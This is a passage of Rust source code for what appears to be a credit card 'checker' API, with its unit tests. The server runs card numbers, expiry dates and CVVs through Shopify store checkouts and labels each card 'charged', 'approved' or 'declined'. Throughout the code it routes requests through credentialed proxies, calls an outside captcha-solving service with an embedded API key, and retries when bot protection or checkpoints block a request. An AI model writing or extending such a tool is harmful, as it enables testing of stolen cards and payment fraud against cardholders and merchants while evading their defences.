            gate_wait: Duration::from_millis(gate_wait_ms),
            worker_sem: Arc::new(Semaphore::new(max_workers)),
            batch_sem: Arc::new(Semaphore::new(batch_workers)),
            stats: Arc::new(Stats::default()),
            addresses,
            debug: Arc::new(Mutex::new(DebugStore::default())),
            start_unix: unix_now(),
            counter: AtomicUsize::new(0),
            deny_list_path: deny_list_path.clone(),
            captcha_api_key: env_string("CAPTCHA_API_KEY", "bDOZkp8UuJGeSaskIHj3_yo0yzR2iQqH"),
            captcha_api_base: env_string("CAPTCHA_API_BASE", "https://api.realapi.dev"),
        });

        let runtime = tokio::runtime::Builder::new_multi_thread()
            .worker_threads(
                4.max(
                    std::thread::available_parallelism()
                        .map(|v| v.get())
                        .unwrap_or(2),
                ),
            )
            .enable_all()
            .build()
            .map_err(|err| format!("runtime init failed: {err}"))?;
        let handle = runtime.handle().clone();
        let listener = TcpListener::bind(("0.0.0.0", port))
            .map_err(|err| format!("bind 0.0.0.0:{port} failed: {err}"))?;
        println!(
            "[api] listening on :{} | sites={} workers={} batch_workers={} card_deadline={}s gate_wait={}ms sites_evicted={}",
            port,
            site_count,
            max_workers,
            batch_workers,
            card_deadline_secs,
            gate_wait_ms,
            read_deny_list_file(&deny_list_path).len()
        );
        for incoming in listener.incoming() {
            let stream = match incoming {
                Ok(stream) => stream,
                Err(_) => continue,
            };
            let state = Arc::clone(&state);
            let handle = handle.clone();
            std::thread::spawn(move || {
                let mut stream = stream;
                if let Some(request) = read_http_request(&mut stream) {
                    let response = handle.block_on(dispatch(request, state));
                    write_http_response(&mut stream, response);
                }
            });
        }
        runtime.shutdown_background();
        Ok(())
    }

    #[cfg(test)]
    mod api_tests {
        use super::*;

        #[test]
        fn api_proxy_normalize_accepts_all_formats_and_redacts_display() {
            let cases = [
                ("proxy.example.com:8080", "http://proxy.example.com:8080"),
                (
                    "proxy.example.com:8080:alice:s3cr3t",
                    "http://alice:s3cr3t@proxy.example.com:8080",
                ),
                (
                    "alice:s3cr3t@proxy.example.com:8080",
                    "http://alice:s3cr3t@proxy.example.com:8080",
                ),
                (
                    "http://alice:s3cr3t@proxy.example.com:8080",
                    "http://alice:s3cr3t@proxy.example.com:8080",
                ),
                (
                    "http://proxy.example.com:8080:alice:s3cr3t",
                    "http://alice:s3cr3t@proxy.example.com:8080",
                ),
                (
                    "socks5://alice:s3cr3t@proxy.example.com:1080",
                    "socks5://alice:s3cr3t@proxy.example.com:1080",
                ),
                (
                    "alice s3cr3t proxy.example.com 8080",
                    "http://alice:s3cr3t@proxy.example.com:8080",
                ),
            ];
            for (raw, expected) in cases {
                let proxy =
                    normalize_proxy(raw).unwrap_or_else(|err| panic!("proxy {raw:?}: {err}"));
                assert_eq!(proxy.normalized.as_deref(), Some(expected));
                assert_eq!(
                    proxy.display,
                    "proxy.example.com:8080 - Live"
                        .replace("8080", if raw.contains("1080") { "1080" } else { "8080" })
                        .as_str()
                );
                assert!(!proxy.display.contains("alice"));
                assert!(!proxy.display.contains("s3cr3t"));
            }
            let empty = normalize_proxy("   ").expect("empty proxy");
            assert!(empty.normalized.is_none());
            assert_eq!(empty.display, "Not Used");
            let err = normalize_proxy("proxy.example.com:99999:alice:supersecret").unwrap_err();
            assert!(err.starts_with("Invalid proxy:"));
            assert!(!err.contains("supersecret"));
        }

        #[test]
        fn api_params_accept_raw_pipe_card_and_proxy_query() {
            let req = HttpRequest {
                method: "GET".to_string(),
                path: "/".to_string(),
                query: "4111111111111111|12|26|123&proxy=host.test:8080:user:pass".to_string(),
                headers: HashMap::new(),
                body: Vec::new(),
            };
            let params = parse_request_params(&req).expect("params");
            assert_eq!(params.cc, "4111111111111111|12|26|123");
            assert_eq!(params.proxy, "host.test:8080:user:pass");
            assert!(params.site.is_empty());
            assert_eq!(params.max_price, None);
        }

        fn test_session() -> DynamicSession {
            DynamicSession::new_default().expect("client")
        }

        fn classify_outcome(session: &DynamicSession, poll_observed: bool) -> CheckOutcome {
            classify_session_outcome(
                session,
                poll_observed,
                11.95,
                Some("USD"),
                "test.myshopify.com",
                Vec::new(),
            )
        }

        fn submit_json(result_type: &str, receipt: Option<Value>, errors: Option<Value>) -> Value {
            let mut submit = serde_json::Map::new();
            submit.insert("__typename".to_string(), json!(result_type));
            if let Some(receipt) = receipt {
                submit.insert("receipt".to_string(), receipt);
            }
            if let Some(errors) = errors {
                submit.insert("errors".to_string(), errors);
            }
            json!({"data": {"submitForCompletion": Value::Object(submit)}})
        }

        #[test]
        fn session_outcome_uses_submit_processed_receipt_without_poll() {
            let mut session = test_session();
            session.capture_submit_json(&submit_json(
                "SubmitSuccess",
                Some(json!({"__typename": "ProcessedReceipt", "id": "receipt-1"})),
                None,
            ));
            let outcome = classify_outcome(&session, false);
            assert_eq!(outcome.outcome, "charged");
            assert_eq!(outcome.response, "ORDER_PLACED");
            assert_eq!(
                outcome.to_json("411111|12|2026|123", "Not Used", "1.0s")["Charged"],
                "True"
            );

            session.capture_poll_json(&json!({
                "errors": [{"extensions": {"code": "POLL_FAILED"}}]
            }));
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "charged");
            assert_eq!(outcome.response, "ORDER_PLACED");

            for alias in [
                "ProcessedReceipt",
                "CompletedReceipt",
                "SuccessReceipt",
                "SuccessfulReceipt",
                "ApprovedReceipt",
            ] {
                assert_eq!(
                    poll_decision_from_parts(Some(alias), None, false, 1, MAX_POLL_ATTEMPTS),
                    PollDecision::Completed,
                    "alias {alias}"
                );
                let mut alias_session = test_session();
                alias_session.capture_poll_json(&json!({
                    "data": {"receipt": {"__typename": alias}}
                }));
                let alias_outcome = classify_outcome(&alias_session, true);
                assert_eq!(alias_outcome.outcome, "charged", "alias {alias}");
                assert_eq!(alias_outcome.response, "ORDER_PLACED", "alias {alias}");
            }
        }

        #[test]
        fn session_outcome_handles_action_required_otp_and_captcha() {
            let mut session = test_session();
            session.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "ActionRequiredReceipt",
                    "action": {"__typename": "CompletePaymentChallenge"}
                }}
            }));
            assert_eq!(
                session.captured_fields().action_type.as_deref(),
                Some("CompletePaymentChallenge")
            );
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "approved");
            assert_eq!(outcome.response, "OTP_REQUIRED");
            assert_eq!(
                outcome.to_json("411111|12|2026|123", "Not Used", "1.0s")["Approved"],
                "True"
            );

            session.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "ActionRequiredReceipt",
                    "action": {"__typename": "CompletePaymentChallengeV2"}
                }}
            }));
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "approved");
            assert_eq!(outcome.response, "OTP_REQUIRED");

            session.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "ActionRequiredReceipt",
                    "action": {"__typename": "CaptchaChallenge"}
                }}
            }));
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "CAPTCHA_REQUIRED");
            assert_eq!(outcome.raw_code, "CAPTCHA_REQUIRED");
            assert!(outcome.captcha_required);
            assert_ne!(outcome.response, "CARD_DECLINED");

            let mut submit_session = test_session();
            submit_session.capture_submit_json(&submit_json(
                "SubmitSuccess",
                Some(json!({
                    "__typename": "ActionRequiredReceipt",
                    "id": "receipt-2",
                    "action": {"__typename": "CompletePaymentChallengeV2"}
                })),
                None,
            ));
            let outcome = classify_outcome(&submit_session, false);
            assert_eq!(outcome.outcome, "approved");
            assert_eq!(outcome.response, "OTP_REQUIRED");
        }

        #[test]
        fn session_outcome_pending_poll_is_error_not_declined() {
            let mut session = test_session();
            session.capture_submit_json(&submit_json(
                "SubmitSuccess",
                Some(json!({"__typename": "ProcessingReceipt", "id": "receipt-3"})),
                None,
            ));
            session.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "ProcessingReceipt",
                    "pollDelay": 700
                }}
            }));
            assert_eq!(session.captured_fields().receipt_poll_delay_ms, Some(700));
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "Poll timeout: receipt still pending");
            assert_eq!(outcome.message, "Poll timeout: receipt still pending");
            let rendered = outcome.to_json("411111|12|2026|123", "Not Used", "1.0s");
            assert_eq!(rendered["Response"], "Poll timeout: receipt still pending");
            assert_eq!(rendered["Charged"], "False");

            session.capture_poll_json(&json!({
                "data": {"receipt": {"__typename": "WaitingReceipt", "pollDelay": 800}}
            }));
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "error");
            assert_ne!(outcome.response, "CARD_DECLINED");
            assert_eq!(outcome.response, "Poll timeout: receipt still pending");

            let mut no_poll = test_session();
            no_poll.capture_submit_json(&submit_json(
                "SubmitSuccess",
                Some(json!({"__typename": "ProcessingReceipt", "id": "receipt-4"})),
                None,
            ));
            let outcome = classify_outcome(&no_poll, false);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "Submit accepted but no receipt");
        }

        #[test]
        fn session_outcome_poll_graphql_error_is_error_and_stops_polling() {
            let mut session = test_session();
            session.capture_submit_json(&submit_json(
                "SubmitSuccess",
                Some(json!({"__typename": "ProcessingReceipt", "id": "receipt-5"})),
                None,
            ));
            session.capture_poll_json(&json!({
                "errors": [{"extensions": {"code": "INVALID_SESSION_TOKEN"}}]
            }));
            assert_eq!(
                plan_poll(session.captured_fields(), 1, MAX_POLL_ATTEMPTS).decision,
                PollDecision::Failed
            );
            let outcome = classify_outcome(&session, true);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "INVALID_SESSION_TOKEN");
            assert_eq!(outcome.raw_code, "INVALID_SESSION_TOKEN");
        }

        #[test]
        fn session_outcome_bot_and_checkpoint_errors_are_retryable_errors() {
            assert_eq!(
                sanitize_api_response("CAPTCHA_METADATA_MISSING", "CAPTCHA_METADATA_MISSING"),
                "CAPTCHA_METADATA_MISSING"
            );
            for code in [
                "CAPTCHA_METADATA_MISSING",
                "CAPTCHA_REQUIRED",
                "BOT_PROTECTION",
                "CHECKPOINT_REQUIRED",
            ] {
                let mut session = test_session();
                session.capture_submit_json(&submit_json(
                    "SubmitRejected",
                    None,
                    Some(json!([{"code": code}])),
                ));
                let outcome = classify_outcome(&session, false);
                assert_eq!(outcome.outcome, "error", "code {code}");
                assert_eq!(outcome.response, code, "code {code}");
                assert_eq!(outcome.raw_code, code, "code {code}");
                assert_ne!(outcome.response, "CARD_DECLINED", "code {code}");
                assert!(is_retryable_check_outcome(&outcome), "code {code}");
                assert_eq!(check_outcome_stat_bucket(outcome.outcome), "error");
                assert_eq!(
                    outcome.to_json("411111|12|2026|123", "Not Used", "1.0s")["Code"],
                    code
                );
            }

            let mut checkpoint = test_session();
            checkpoint.capture_submit_json(&submit_json("CheckpointDenied", None, None));
            let outcome = classify_outcome(&checkpoint, false);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "CHECKPOINT_REQUIRED");
            assert_eq!(outcome.raw_code, "CHECKPOINT_REQUIRED");
            assert!(is_retryable_check_outcome(&outcome));

            let mut poll_captcha = test_session();
            poll_captcha.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "FailedReceipt",
                    "processingError": {
                        "__typename": "PaymentFailed",
                        "code": "CAPTCHA_REQUIRED"
                    }
                }}
            }));
            let outcome = classify_outcome(&poll_captcha, true);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "CAPTCHA_REQUIRED");
            assert_eq!(outcome.raw_code, "CAPTCHA_REQUIRED");
            assert!(is_retryable_check_outcome(&outcome));

            let mut submit_failed = test_session();
            let mut failed = serde_json::Map::new();
            failed.insert("__typename".to_string(), json!("SubmitFailed"));
            failed.insert("reason".to_string(), json!("CAPTCHA_METADATA_MISSING"));
            submit_failed.capture_submit_json(&json!({
                "data": {"submitForCompletion": Value::Object(failed)}
            }));
            let outcome = classify_outcome(&submit_failed, false);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "CAPTCHA_METADATA_MISSING");
            assert_eq!(outcome.raw_code, "CAPTCHA_METADATA_MISSING");

            let mut declined = test_session();
            declined.capture_poll_json(&json!({
                "data": {"receipt": {
                    "__typename": "FailedReceipt",
                    "processingError": {
                        "__typename": "PaymentFailed",
                        "code": "CARD_DECLINED"
                    }
                }}
            }));
            let outcome = classify_outcome(&declined, true);
            assert_eq!(outcome.outcome, "declined");
            assert_eq!(outcome.response, "CARD_DECLINED");
            assert!(!is_retryable_check_outcome(&outcome));

            let mut pending_terms = test_session();
            pending_terms.capture_submit_json(&submit_json(
                "SubmitRejected",
                None,
                Some(json!([{"code": "WAITING_PENDING_TERMS"}])),
            ));
            let outcome = classify_outcome(&pending_terms, false);
            assert_eq!(outcome.outcome, "error");
            assert_eq!(outcome.response, "WAITING_PENDING_TERMS");
            assert_eq!(outcome.raw_code, "WAITING_PENDING_TERMS");
            assert!(is_retryable_check_outcome(&outcome));
        }
    }
}

/// Binary entry point (the file also remains usable as a library/test module).
#[allow(dead_code)]
fn main() {
    api::main();
}
